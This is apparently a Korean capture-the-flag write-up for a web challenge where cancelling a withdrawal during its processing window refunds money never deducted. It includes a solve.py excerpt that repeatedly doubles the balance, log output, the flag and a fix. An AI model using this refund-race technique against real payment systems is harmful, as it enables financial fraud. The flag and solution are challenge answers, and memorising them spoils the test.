# Netting Never Sleeps

- 분야: Web (도메인: fin)
- 점수: 235
- 플래그: `LISATHON{c4nc3l_1n_th3_pr0c3ss1ng_w1nd0w}`
- 풀이 시각: 2026-12-12 09:32~09:35 KST
- 원본 기록: `web/netting/notes.md`

## 문제 요약

`https://netting.ctf.schlisa.org`. 출금 요청은 큐에 들어가고 워커가 은행을 호출한 뒤 정산한다. 출금은 `processing` 상태일 때만 취소할 수 있다. $500으로 시작해 $50,000짜리 `/report`를 사야 한다.

## 핵심 원리

상태 전이와 잔액 변경이 어긋난 비즈니스 로직 결함(경쟁 창 안의 취소).

- 출금을 만들 때 잔액을 홀드하거나 차감하지 않고, 정산(settle) 시점에 차감한다.
- 그런데 취소 핸들러는 "이미 차감되었다"고 가정하고 금액을 돌려준다.
- 워커는 settle 직전 상태를 다시 보고 canceled면 건너뛰므로(`settle_skipped`) 차감은 끝내 일어나지 않는다.
- 결과적으로 processing 중 취소 1번 = 공짜 입금이다. 잔액 전액을 출금하고 취소하면 잔액이 2배가 된다.

## 풀이 과정

1. 정상 출금 1건 관찰(curl, `sse1.txt`): queued → 약 1.1초 뒤 `bank_call_started`(= processing) → 약 0.8초 뒤 `settled`. 잔액은 500을 유지하다 settled 무렵 400이 되었다. 차감은 정산 때 일어난다.
2. processing 중 취소 1회(`probe.py 100 1`, `cap_probe1.txt`): SSE로 `bank_call_started`를 받자마자 `POST /cancel/{id}` → 200 `refunded:100, balance:500`, 워커는 `settle_skipped`. 취소 전 잔액 400(1번 관찰에서 정산된 뒤의 잔액)에서 취소 후 500이 되었다. 아직 빠지지도 않은 100을 "환불"받은 것이다.
3. 동시 취소 2회(`probe.py 100 2`, `cap_probe2.txt`): 하나는 200, 하나는 409 `not cancellable in state canceled`. 상태 검사는 제대로 동작해서 이중 환불 가설은 아니었다. 이익은 2번의 버그에서 나온다.
4. 풀이(`solve.py`, `cap_solve.txt`): 매 라운드 잔액 전액을 출금하고 processing에 들어가면 취소해 잔액을 2배로 만든다. 600 → 1200 → ... → 76800(7라운드, 요청 약 30회). `GET /report`로 플래그를 받았다(`report_response.txt`).
5. 재현(`cap_solve2.txt`): 새 세션, 취소 1회 설정으로 500 → 64000(7라운드), 같은 플래그.

`solve.py`는 처음엔 취소 2회로 돌렸고, 원인 분석 뒤 1회(`N_CANCEL = 1`)로 바꿨다.

핵심 코드(`solve.py` 발췌):

```python
def sse():   # /events?session=... 를 구독해 bank_call_started 이벤트를 표시
    ...
    if ev["event"] == "bank_call_started":
        started(ev["id"]).set()

def one_round(amount):
    st, body = req("POST", "/withdraw", {"amount": amount})
    wid = json.loads(body)["id"]
    if not started(wid).wait(20):
        raise SystemExit("no bank_call_started event")
    res.append(req("POST", f"/cancel/{wid}"))   # N_CANCEL = 1
    time.sleep(1.5)  # 워커가 settle_skipped를 마칠 때까지 대기

for rnd in range(12):
    b = balance()
    if b >= TARGET: break
    one_round(b)
st, body = req("GET", "/report")
```

## 재현 명령

```bash
py -3.13 solve.py   # session.txt를 쓰고, 없으면 새로 만든다
```

## 검증

`cap_solve2.txt` 발췌:

```
round 0 balance 500.0
cancel (200, '{"id":"980bfd476062","status":"canceled","refunded":500.0,"balance":1000.0}')
SSE {... 'event': 'settle_skipped', 'id': '980bfd476062', 'status': 'canceled'}
...
round 7 balance 64000.0
report 200
```

`report_response.txt`:

```
{"flag":"LISATHON{c4nc3l_1n_th3_pr0c3ss1ng_w1nd0w}","report":"premium settlement report"}
```

2회 재현했고 미끼 문구는 없었다.

## 대책(노트 기록)

출금 요청 시점에 잔액을 차감(홀드)하거나, 환불 금액을 "실제로 차감된 금액"으로 계산하고 상태 전이와 잔액 변경을 한 트랜잭션으로 묶는다.

## 전체 스크립트

- `web/netting/solve.py`
- 탐색용: `web/netting/probe.py`
- 로그: `sse1.txt`, `cap_probe1.txt`, `cap_probe2.txt`, `cap_solve.txt`, `cap_solve2.txt`, `report_response.txt`
